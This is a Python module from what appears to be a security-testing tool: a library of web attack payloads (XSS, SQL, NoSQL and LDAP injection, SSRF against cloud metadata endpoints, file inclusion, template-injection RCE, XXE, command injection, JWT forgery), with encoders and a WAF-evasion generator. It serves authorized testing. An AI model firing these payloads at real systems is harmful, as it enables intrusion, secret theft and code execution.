"""Curated payload library and encoders for authorized security testing.

The library is intentionally *reference material*: each entry documents the
context it applies to, the associated CWE and the ATT&CK mapping used by the
reporting layer. The ``{CANARY}`` placeholder is replaced by a unique marker so
reflections / executions can be detected reliably.
"""
from __future__ import annotations

import base64
import html
import json
import random
import re
from typing import Any, Dict, Iterable, List, Optional
from urllib.parse import quote, quote_plus

ENCODERS = [
    "raw", "url", "double_url", "url_plus", "base64", "hex", "html",
    "unicode", "json", "mixed_case", "sql_comment",
]

_CWE_ATTACK = {
    "xss": (["CWE-79"], ["T1059.007"]),
    "sqli": (["CWE-89"], ["T1190"]),
    "ssrf": (["CWE-918"], ["T1190"]),
    "lfi": (["CWE-22", "CWE-98"], ["T1005"]),
    "ssti": (["CWE-1336"], ["T1190"]),
    "xxe": (["CWE-611"], ["T1005"]),
    "command_injection": (["CWE-78"], ["T1059"]),
    "open_redirect": (["CWE-601"], ["T1566.002"]),
    "nosqli": (["CWE-943"], ["T1190"]),
    "ldap": (["CWE-90"], ["T1087.002"]),
    "xpath": (["CWE-643"], ["T1190"]),
    "crlf": (["CWE-93"], ["T1190"]),
    "prototype_pollution": (["CWE-1321"], ["T1190"]),
    "jwt": (["CWE-347"], ["T1550.001"]),
}

# Each entry: (name, payload, context, note)
PAYLOADS: Dict[str, List[Dict[str, str]]] = {
    "xss": [
        {"name": "script-canary", "payload": "<script>alert('{CANARY}')</script>", "context": "html", "note": "Baseline reflected XSS probe."},
        {"name": "img-onerror", "payload": "<img src=x onerror=alert('{CANARY}')>", "context": "html-attr", "note": "Works when <script> is filtered."},
        {"name": "svg-onload", "payload": "<svg/onload=alert('{CANARY}')>", "context": "html", "note": "SVG event handler variant."},
        {"name": "details-toggle", "payload": "<details open ontoggle=alert('{CANARY}')>", "context": "html", "note": "No user interaction once rendered."},
        {"name": "javascript-uri", "payload": "javascript:alert('{CANARY}')", "context": "href/src", "note": "For URL sinks and redirects."},
        {"name": "attr-breakout", "payload": "\"><img src=x onerror=alert('{CANARY}')>", "context": "html-attr", "note": "Break out of a quoted attribute."},
        {"name": "polyglot", "payload": "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert('{CANARY}') )//", "context": "mixed", "note": "Classic polyglot for unknown sinks."},
        {"name": "dom-hash", "payload": "#<img src=x onerror=alert('{CANARY}')>", "context": "dom", "note": "DOM sink fed from location.hash."},
    ],
    "sqli": [
        {"name": "auth-bypass", "payload": "' OR '1'='1' -- -", "context": "string", "note": "Classic boolean auth bypass."},
        {"name": "union-null", "payload": "' UNION SELECT NULL-- -", "context": "string", "note": "Column-count discovery starting point."},
        {"name": "error-based", "payload": "' AND 1=CAST((SELECT version()) AS int)-- -", "context": "string", "note": "PostgreSQL error-based probe."},
        {"name": "time-based", "payload": "' AND 1=(SELECT 1 FROM PG_SLEEP(5))-- -", "context": "string", "note": "Blind confirmation, PostgreSQL."},
        {"name": "time-based-mysql", "payload": "' AND SLEEP(5)-- -", "context": "string", "note": "Blind confirmation, MySQL."},
        {"name": "boolean-diff", "payload": "' AND 1=1-- -", "context": "string", "note": "Compare with the 1=2 variant for a differential oracle."},
        {"name": "json-operator", "payload": "' OR JSON_EXTRACT('{}','$') IS NOT NULL-- -", "context": "string", "note": "JSON-aware backend variant."},
    ],
    "ssrf": [
        {"name": "loopback", "payload": "http://127.0.0.1:{CANARY_PORT}/", "context": "url", "note": "Internal reachability baseline."},
        {"name": "metadata-aws", "payload": "http://169.254.169.254/latest/meta-data/", "context": "url", "note": "AWS IMDSv1; IMDSv2 requires a token."},
        {"name": "metadata-gcp", "payload": "http://metadata.google.internal/computeMetadata/v1/", "context": "url", "note": "Requires Metadata-Flavor: Google header."},
        {"name": "metadata-azure", "payload": "http://169.254.169.254/metadata/instance?api-version=2021-02-01", "context": "url", "note": "Requires Metadata: true header."},
        {"name": "dns-rebind", "payload": "http://{CANARY}.rebind.example/", "context": "url", "note": "Use with a controlled rebinding domain."},
        {"name": "ipv6-loopback", "payload": "http://[::1]:{CANARY_PORT}/", "context": "url", "note": "Bypasses naive dotted-quad filters."},
        {"name": "decimal-ip", "payload": "http://2130706433:{CANARY_PORT}/", "context": "url", "note": "127.0.0.1 encoded as a decimal integer."},
    ],
    "lfi": [
        {"name": "passwd", "payload": "../../../../etc/passwd", "context": "path", "note": "POSIX baseline; use the Windows variant on IIS."},
        {"name": "win-ini", "payload": "..\\..\\..\\..\\Windows\\win.ini", "context": "path", "note": "Windows baseline."},
        {"name": "php-filter", "payload": "php://filter/convert.base64-encode/resource=index.php", "context": "path", "note": "Source disclosure without execution."},
        {"name": "php-input", "payload": "php://input", "context": "path", "note": "Only useful when the include executes input."},
        {"name": "data-wrapper", "payload": "data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+", "context": "path", "note": "Requires allow_url_include."},
        {"name": "proc-environ", "payload": "/proc/self/environ", "context": "path", "note": "Credential and secret harvesting on Linux."},
        {"name": "log-poison", "payload": "/var/log/apache2/access.log", "context": "path", "note": "Pair with a User-Agent carrying PHP code."},
    ],
    "ssti": [
        {"name": "jinja-math", "payload": "{{7*7}}", "context": "template", "note": "Expect 49 for Jinja2/Twig."},
        {"name": "jinja-config", "payload": "{{config}}", "context": "template", "note": "Flask configuration disclosure."},
        {"name": "freemarker-math", "payload": "${7*7}", "context": "template", "note": "Freemarker/Velocity family."},
        {"name": "erb-math", "payload": "<%= 7*7 %>", "context": "template", "note": "Ruby ERB."},
        {"name": "jinja-rce", "payload": "{{cycler.__init__.__globals__.os.popen('id').read()}}", "context": "template", "note": "RCE only on an authorized target."},
        {"name": "twig-rce", "payload": "{{['id']|filter('system')}}", "context": "template", "note": "Twig 2/3 filter abuse."},
    ],
    "xxe": [
        {"name": "file-read", "payload": "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>", "context": "xml", "note": "In-band file disclosure."},
        {"name": "oob-dtd", "payload": "<!DOCTYPE foo [<!ENTITY % ext SYSTEM \"http://{CANARY}/dtd.dtd\"> %ext;]><foo/>", "context": "xml", "note": "Blind OOB; host dtd.dtd on your collaborator."},
        {"name": "ssrf-internal", "payload": "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"http://127.0.0.1:{CANARY_PORT}/\">]><foo>&xxe;</foo>", "context": "xml", "note": "Turns XXE into SSRF."},
        {"name": "svg-upload", "payload": "<?xml version=\"1.0\"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM \"file:///etc/hostname\">]><svg>&xxe;</svg>", "context": "file-upload", "note": "SVG avatar/import endpoints."},
    ],
    "command_injection": [
        {"name": "semicolon", "payload": "; id", "context": "shell", "note": "POSIX command separator."},
        {"name": "pipe", "payload": "| id", "context": "shell", "note": "Feeds output of id to the response."},
        {"name": "subshell", "payload": "$(id)", "context": "shell", "note": "Useful inside quoted arguments."},
        {"name": "backtick", "payload": "`id`", "context": "shell", "note": "Alternative substitution syntax."},
        {"name": "newline", "payload": "%0aid", "context": "shell", "note": "Newline injection after URL decoding."},
        {"name": "win-amp", "payload": "& whoami", "context": "cmd", "note": "Windows cmd.exe separator."},
        {"name": "win-pipe", "payload": "| whoami", "context": "cmd", "note": "Windows cmd.exe pipe."},
    ],
    "open_redirect": [
        {"name": "absolute", "payload": "https://{CANARY}.example/", "context": "url", "note": "External redirect baseline."},
        {"name": "protocol-relative", "payload": "//{CANARY}.example/", "context": "url", "note": "Bypasses naive startswith('/') checks."},
        {"name": "backslash", "payload": "/\\{CANARY}.example/", "context": "url", "note": "Browser normalises backslashes."},
        {"name": "userinfo", "payload": "https://target.example@{CANARY}.example/", "context": "url", "note": "Confuses naive host allowlists."},
        {"name": "encoded-scheme", "payload": "https%3A%2F%2F{CANARY}.example%2F", "context": "url", "note": "Post-decoding allowlist bypass."},
    ],
    "nosqli": [
        {"name": "auth-ne", "payload": "{\"username\":{\"$ne\":null},\"password\":{\"$ne\":null}}", "context": "json", "note": "MongoDB operator injection auth bypass."},
        {"name": "regex", "payload": "{\"username\":{\"$regex\":\"^admin\"},\"password\":{\"$ne\":null}}", "context": "json", "note": "Enumerates usernames."},
        {"name": "where", "payload": "{\"$where\":\"sleep(5000) || true\"}", "context": "json", "note": "Blind timing oracle."},
        {"name": "query-param", "payload": "username[$ne]=x&password[$ne]=x", "context": "form", "note": "PHP-style array parameter injection."},
    ],
    "ldap": [
        {"name": "auth-bypass", "payload": "*)(uid=*))(|(uid=*", "context": "ldap-filter", "note": "Classic filter breakout."},
        {"name": "wildcard", "payload": "*", "context": "ldap-filter", "note": "Attribute enumeration starting point."},
        {"name": "blind-char", "payload": "*)(cn=A*", "context": "ldap-filter", "note": "Character-at-a-time enumeration."},
    ],
    "xpath": [
        {"name": "auth-bypass", "payload": "' or '1'='1", "context": "xpath", "note": "XPath string breakout."},
        {"name": "blind", "payload": "' or name()='user' or '1'='2", "context": "xpath", "note": "Node-name probing."},
    ],
    "crlf": [
        {"name": "header-inject", "payload": "%0d%0aX-Injected: {CANARY}", "context": "header", "note": "Response splitting / header injection."},
        {"name": "log-inject", "payload": "%0d%0a{dummy}%0d%0a", "context": "log", "note": "Forge a log entry."},
    ],
    "prototype_pollution": [
        {"name": "proto-json", "payload": "{\"__proto__\":{\"isAdmin\":true}}", "context": "json", "note": "Server-side merge sink."},
        {"name": "constructor", "payload": "{\"constructor\":{\"prototype\":{\"isAdmin\":true}}}", "context": "json", "note": "Bypasses __proto__ filters."},
        {"name": "query-string", "payload": "__proto__[isAdmin]=true&__proto__[polluted]={CANARY}", "context": "form", "note": "qs / URLSearchParams style parsers."},
    ],
    "jwt": [
        {"name": "alg-none", "payload": "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9.", "context": "header", "note": "Signature stripping baseline."},
        {"name": "kid-traversal", "payload": "{\"alg\":\"HS256\",\"kid\":\"../../dev/null\"}", "context": "header", "note": "Kid path traversal to a known key."},
        {"name": "jku-inject", "payload": "{\"alg\":\"RS256\",\"jku\":\"https://{CANARY}.example/jwks.json\"}", "context": "header", "note": "Point the verifier at attacker keys."},
    ],
}


def list_categories() -> List[str]:
    return sorted(PAYLOADS)


def get_payloads(category: Optional[str] = None) -> List[Dict[str, Any]]:
    categories = [category] if category else list_categories()
    if category and category not in PAYLOADS:
        raise KeyError("unknown payload category: %s" % category)
    items: List[Dict[str, Any]] = []
    for name in categories:
        cwe, attack = _CWE_ATTACK.get(name, ([], []))
        for entry in PAYLOADS[name]:
            enriched = dict(entry)
            enriched.update({
                "category": name,
                "cwe": list(cwe),
                "attack": list(attack),
                "reference": "PayloadsAllTheThings/%s" % name,
            })
            items.append(enriched)
    return items


def search_payloads(query: str) -> List[Dict[str, Any]]:
    needle = str(query or "").strip().lower()
    if not needle:
        return get_payloads()
    return [
        item for item in get_payloads()
        if needle in item["payload"].lower()
        or needle in item["name"].lower()
        or needle in item["category"].lower()
        or needle in item["note"].lower()
    ]


def encode(payload: str, encoder: str = "raw", canary: str = "dE7x") -> str:
    """Encode a payload for a specific transport/context."""
    text = str(payload).replace("{CANARY}", canary)
    encoder = (encoder or "raw").lower()
    if encoder == "raw":
        return text
    if encoder == "url":
        return quote(text, safe="")
    if encoder == "double_url":
        return quote(quote(text, safe=""), safe="")
    if encoder == "url_plus":
        return quote_plus(text)
    if encoder == "base64":
        return base64.b64encode(text.encode("utf-8")).decode("ascii")
    if encoder == "hex":
        return "".join("\\x%02x" % byte for byte in text.encode("utf-8"))
    if encoder == "html":
        return html.escape(text, quote=True)
    if encoder == "unicode":
        return "".join("\\u%04x" % ord(char) for char in text)
    if encoder == "json":
        return json.dumps(text)[1:-1]
    if encoder == "mixed_case":
        return "".join(char.upper() if random.random() < 0.5 else char.lower() for char in text)
    if encoder == "sql_comment":
        return re.sub(r"\s+", "/**/", text)
    raise ValueError("unknown encoder: %s (available: %s)" % (encoder, ", ".join(ENCODERS)))


def render(
    category: str,
    *,
    encoder: str = "raw",
    canary: str = "dE7x",
    canary_port: int = 8080,
) -> List[Dict[str, Any]]:
    """Return encoded payloads ready to paste into a request."""
    rendered = []
    for item in get_payloads(category):
        payload = item["payload"].replace("{CANARY_PORT}", str(canary_port))
        rendered.append({
            "name": item["name"],
            "category": category,
            "context": item["context"],
            "payload": encode(payload, encoder, canary),
            "raw": payload,
            "encoder": encoder,
            "note": item["note"],
            "cwe": item["cwe"],
            "attack": item["attack"],
        })
    return rendered


def wordlist(category: str, encoder: str = "raw", canary: str = "dE7x") -> List[str]:
    return [item["payload"] for item in render(category, encoder=encoder, canary=canary)]


def waf_bypass_variants(payload: str) -> List[Dict[str, str]]:
    """Generate common WAF-evasion representations of a payload."""
    text = str(payload)
    variants = [
        {"technique": "mixed-case", "payload": "".join(
            char.upper() if index % 2 else char.lower() for index, char in enumerate(text))},
        {"technique": "url-encode", "payload": quote(text, safe="")},
        {"technique": "double-url-encode", "payload": quote(quote(text, safe=""), safe="")},
        {"technique": "html-entities", "payload": html.escape(text, quote=True)},
        {"technique": "unicode-escape", "payload": "".join("\\u%04x" % ord(char) for char in text)},
        {"technique": "sql-comments", "payload": re.sub(r"\s+", "/**/", text)},
        {"technique": "tab-newline", "payload": re.sub(r"\s+", "%09%0a", text)},
        {"technique": "null-byte", "payload": text + "%00"},
    ]
    return [variant for variant in variants if variant["payload"] != text]
